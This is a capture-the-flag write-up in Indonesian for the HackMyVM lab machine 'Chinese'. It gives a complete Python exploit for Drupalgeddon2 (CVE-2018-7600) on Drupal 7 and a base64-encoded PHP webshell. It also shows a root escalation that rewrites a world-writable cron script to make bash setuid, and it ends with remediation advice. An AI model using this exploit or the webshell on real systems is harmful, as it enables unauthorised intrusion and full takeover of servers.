# HackMyVM: Chinese Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | Chinese |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 6.7p1, `80/tcp` Apache 2.4.10 + Drupal 7.57, `111/tcp` rpcbind, `55913/tcp` rpc.statd |
| Kerentanan | CVE-2018-7600 (Drupalgeddon2), CWE-732 skrip yang bisa ditulis siapa saja dan dijalankan cron root |
| Tanggal | 2026-12-01 |

Mesin ini nyambung bridged ke Wi-Fi yang sama dengan host, jadi IP-nya dapat dari DHCP router dan bisa berubah tiap boot. MAC-nya tetap. Web root-nya jalan Drupal 7.57, yang rentan Drupalgeddon2, jadi dua request HTTP sudah cukup buat jalanin perintah sebagai `www-data`. Di folder web ada hint yang ngarah ke brute force login dan upload module, tapi CVE-nya bikin langkah itu gak perlu. Dari situ, `/opt/task.sh` bisa ditulis siapa saja dan root ngejalaninnya tiap menit lewat cron, jadi satu baris di file itu bikin `/bin/bash` setuid dan dua flag-nya kebuka.

Langkah web-nya CVE-2018-7600. Langkah root-nya gak punya CVE, itu CWE-732: skrip yang bisa ditulis user lokal mana pun dan dijalankan cron root tiap menit.

```mermaid
flowchart LR
    A["Wi-Fi 2<br/>192.168.1.5/24"] -->|"ARP"| B["192.168.1.7<br/>Drupal 7.57"]
    B -->|"seed user_pass<br/>lalu render name/#value"| C["www-data<br/>webshell.php"]
    C -->|"task.sh bisa ditulis<br/>cron jalan sebagai root"| D["/bin/bash setuid"]
    D --> E["root"]
```

## 1. Menemukan IP

IP-nya gak kelihatan di dalam guest, dan mesinnya nolak ICMP, jadi ping gak ngasih apa-apa. ARP satu-satunya yang masih balas, dan satu baris ini cukup:

```powershell
PS C:\Users\ASUS> Get-NetNeighbor -AddressFamily IPv4 | Where-Object LinkLayerAddress -like '08-00-27*' | Select-Object IPAddress, LinkLayerAddress, State, InterfaceAlias

IPAddress   LinkLayerAddress  State InterfaceAlias
---------   ----------------  ----- --------------
192.168.1.7 08-00-27-0F-F0-15 Stale Wi-Fi 2
```

`08:00:27` itu OUI VirtualBox, jadi router dan HP gak ikut kelihatan. `Stale` bukan masalah: cache-nya cuma belum di-refresh, dan paket apa pun ke IP itu bikin statusnya `Reachable`. Kalau habis boot cache-nya bisa kosong, dan satu paket ke subnet sudah cukup buat ngisinya.

## 2. Nmap

Mesinnya nolak ICMP, jadi `-Pn` wajib. Tanpa itu nmap bilang host-nya mati sebelum ngirim SYN. Scan SYN penuh dari root WSL:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sS -p- -T4 --min-rate 4000 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:00 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0030s latency).
Not shown: 65531 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
111/tcp   open  rpcbind
55913/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 13.97 seconds
```

`55913` belum punya nama service sampai nmap nanya portmapper. Deteksi versi ke keempat port:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -sT -sC -sV -p 22,80,111,55913 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-01 09:03 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0011s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey:
|   1024 64:cb:cb:c4:71:64:07:91:29:a7:81:da:00:ca:cd:7d (DSA)
|   2048 99:20:30:59:a7:03:9e:fa:9d:12:bb:39:64:54:0a:0b (RSA)
|   256 6a:c9:ba:44:fc:d2:d5:b0:27:bf:f8:71:3b:23:2a:38 (ECDSA)
|_  256 cb:2c:93:2b:30:d2:03:25:f0:6b:84:c2:de:12:8d:09 (ED25519)
80/tcp    open  http    Apache httpd 2.4.10 ((Debian))
| http-robots.txt: 36 disallowed entries (15 shown)
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
|_/LICENSE.txt /MAINTAINERS.txt
|_http-title: Welcome to 192.168.226.134 | 192.168.226.134
|_http-server-header: Apache/2.4.10 (Debian)
|_http-generator: Drupal 7 (http://drupal.org)
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          33801/udp   status
|   100024  1          47180/tcp6  status
|   100024  1          49627/udp6  status
|_  100024  1          55913/tcp   status
55913/tcp open  status  1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done at 2026-12-01 09:03 +0700; 1 IP address (1 host up) scanned in 16.82 seconds
```

Ada empat hal yang menonjol:

- `OpenSSH 6.7p1` dengan `deb8u4` itu Debian 8 di atas Apache 2.4.10, jadi mesinnya udah tua dan exploit web berbasis versi cukup masuk akal.
- Port 80 itu Drupal 7, dan `robots.txt` nyebutin titik masuk standarnya (`CHANGELOG.txt`, `install.php`, `cron.php`).
- `55913` itu `rpc.statd` (RPC #100024), kebuka karena `rpcbind` dengerin. Port-nya dinamis dan cuma ketahuan lewat `rpcinfo`.
- Judul halamannya masih `192.168.226.134`, alamat tempat image ini dibangun. Mismatch itu dari mesinnya sendiri, bukan redirect.

Port 80 menyajikan situs Drupal:

<img src="chinese-web.png" alt="Situs Drupal di port 80 pada 192.168.1.7" width="100%">

## 3. Drupal 7.57 jadi RCE

`/CHANGELOG.txt` nyebutin versi persisnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.7/CHANGELOG.txt | head

Drupal 7.57, 2018-02-21
-----------------------
- Fixed security issues (multiple vulnerabilities). See SA-CORE-2018-001.

Drupal 7.56, 2017-06-21
-----------------------
- Fixed security issues (access bypass). See SA-CORE-2017-003.

Drupal 7.55, 2017-06-07
```

<img src="changelog.png" alt="Drupal 7.57 di CHANGELOG.txt" width="100%">

Patch CVE-2018-7600 baru masuk di 7.58, jadi 7.57 itu rilis 7.x terakhir yang rentan. Selisih versi itu yang jadi rencananya: versinya sendiri sudah cukup, dan form API 7.x butuh dua request, bukan satu.

Request yang sering dicomot dari PoC publik (`element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`) itu jalur Drupal 8. Kalau ditembak ke mesin ini, hasilnya cuma form register:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -X POST "http://192.168.1.7/?q=user/register&element_parents=account%2Fmail%2F%23value&ajax_form=1&_wrapper_format=drupal_ajax" \
  --data "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id" -o /dev/null -w "%{http_code} %{size_download}\n"
200 8466
```

Dua angka itu dari `-w`: HTTP 200 dan 8466 byte HTML, tanpa output perintah.

Drupal 7 butuh dua request. Request pertama nyuntik render array yang bawa `#post_render` ke form `user_pass`. Request kedua minta endpoint AJAX file nge-render subtree `name/#value`, dan callback-nya jalan.

Runner kecil ini ngelakuin dua langkah itu tanpa exploit-db atau Metasploit:

```python
#!/usr/bin/env python3
import re, html, sys, urllib.parse, urllib.request

B = "http://192.168.1.7"

def send(u, d=None):
    r = urllib.request.Request(u, data=urllib.parse.urlencode(d).encode() if d else None)
    with urllib.request.urlopen(r, timeout=20) as x:
        return x.read().decode("utf-8", "ignore")

def run(cmd):
    q = urllib.parse.quote(cmd, safe="")
    page = send(B + "/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru"
                   "&name%5B%23markup%5D=" + q + "&name%5B%23type%5D=markup",
                {"form_id": "user_pass", "_triggering_element_name": "name"})
    bid = re.search(r'name="form_build_id" value="([^"]+)"', page).group(1)
    res = html.unescape(send(B + "/?q=file/ajax/name/%23value/" + bid,
                             {"form_build_id": bid}))
    print(re.sub(r"<[^>]+>", "", res.split('[{"command"')[0]))

run(" ".join(sys.argv[1:]))
```

Simpan sebagai `d7.py`, bikin bisa dieksekusi, lalu jalankan:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nano d7.py
# tempel kode di atas, lalu Ctrl+O, Enter, Ctrl+X

┌──(nothspec㉿Nothspec)-[~]
└─$ chmod +x d7.py
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "id; hostname; uname -r"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
3.16.0-6-amd64
```

Form id-nya berubah tiap jalan, makanya runner-nya baca ulang dari response pertama, bukan hardcode.

---

## 4. Shell sebagai www-data

Satu perintah per request cukup buat enumerasi, tapi webshell lebih enak. Base64 ngejaga tag PHP dari shell dan URL encoder:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ./d7.py "echo PD9waHAKaWYoaXNzZXQoJF9HRVRbJ2NtZCddKSl7CiAgICBlY2hvICI8cHJlPiI7CiAgICBzeXN0ZW0oJF9HRVRbJ2NtZCddKTsKICAgIGVjaG8gIjwvcHJlPiI7Cn0KPz4= | base64 -d > /var/www/html/webshell.php; ls -l /var/www/html/webshell.php"
-rw-r--r-- 1 www-data www-data 98 Dec  1 12:33 /var/www/html/webshell.php
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=id; hostname"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
```

Semua balasan dibungkus `<pre>`, jadi pembungkusnya gak saya tulis lagi mulai dari sini.

Folder web juga nyimpen hint bawaan mesinnya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/html/hint.txt"

[Clue]
1. Try brute-force the Drupal login page.
2. Administrator can install modules via archive upload.
3. Once you gain web access, look for path to root.
```

<img src="hint-web.png" alt="hint.txt di web root berisi jalur yang dimaksud" width="100%">

Itu jalur yang dimaksud pembuatnya: brute force login, install module dari archive, dapat eksekusi PHP. CVE-nya nyampe ke shell `www-data` yang sama cuma pakai dua request, jadi langkah login-nya gak pernah kejadian.

<img src="login-web.png" alt="Halaman login Drupal yang dimaksud hint" width="100%">

Flag user ada di sebelah web root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---
```

---

## 5. Root lewat cron dan skrip yang bisa ditulis

Dengan shell `www-data`, pertanyaan berikutnya apa yang root biarin bisa ditulis dan apa yang root jalanin pakai jadwal, jadi yang pertama dicek itu `/opt` dan tabel cron:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -la /opt; grep task /etc/crontab"
total 12
drwxr-xr-x  2 root root 4096 Sep 13 08:04 .
drwxr-xr-x 30 root root 4096 Oct 29 21:02 ..
-rwxrwxrwx  1 root root   12 Sep 13 10:44 task.sh
* * * * * root /opt/task.sh
```

`task.sh` milik root tapi bisa ditulis siapa saja, dan cron ngejalaninnya tiap menit sebagai root. Isi aslinya cuma shebang:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /opt/task.sh"
#!/bin/bash
```

Reverse shell bisa, tapi mesin ini gak butuh itu. Cukup bikin `/bin/bash` setuid:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=printf '#!/bin/bash\nchmod +s /bin/bash\n' > /opt/task.sh; ls -l /opt/task.sh"
-rwxrwxrwx 1 root root 31 Dec  1 10:44 /opt/task.sh
```

Tunggu cron menit berikutnya, terus cek:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=ls -l /bin/bash"
-rwsr-sr-x 1 root root 1029624 Nov  6  2016 /bin/bash
```

`bash -p` ngejaga privilege setuid, jadi shell-nya root:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'id; hostname'"
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
chinese
```

---

## 6. Flag

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=cat /var/www/user.txt"
--- Objective Secured ---

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -G http://192.168.1.7/webshell.php --data-urlencode "cmd=/bin/bash -p -c 'cat /root/root.txt'"
--- Objective Secured ---
```

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/var/www/user.txt` | bisa dibaca sebagai `www-data`, jadi webshell sudah dapat sebelum privesc |
| Root | `/root/root.txt` | cuma root yang bisa baca, jadi butuh shell setuid |

---

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Core Drupal ketinggalan di 7.57 | CVE-2018-7600 ngasih eksekusi kode tanpa login | Update ke rilis 7.x terakhir atau pindah dari Drupal 7 |
| 2 | `/opt/task.sh` bisa ditulis siapa saja dan cron root ngejalaninnya | User lokal mana pun jadi root | `chmod 755`, biarin milik root, dan jangan taruh skrip cron di path yang bisa ditulis |
| 3 | `hint.txt` di web root nyebutin jalur serangan yang dimaksud | Ngarahin penyerang ke brute force login dan upload module | Jangan simpan catatan di docroot |
| 4 | `rpcbind` dan `rpc.statd` kebuka di 111 dan 55913 | Tambahan permukaan pre-auth yang gak perlu di web server | Matikan `rpcbind` atau tutup port-nya |
| 5 | Basis Debian 8 dengan OpenSSH 6.7p1 | End of life, gak ada update keamanan | Upgrade OS |

Dua kesalahan yang nentuin mesin ini bisa diambil alih: Drupal tua yang bisa diakses siapa saja, dan skrip cron root yang bisa ditulis siapa saja.
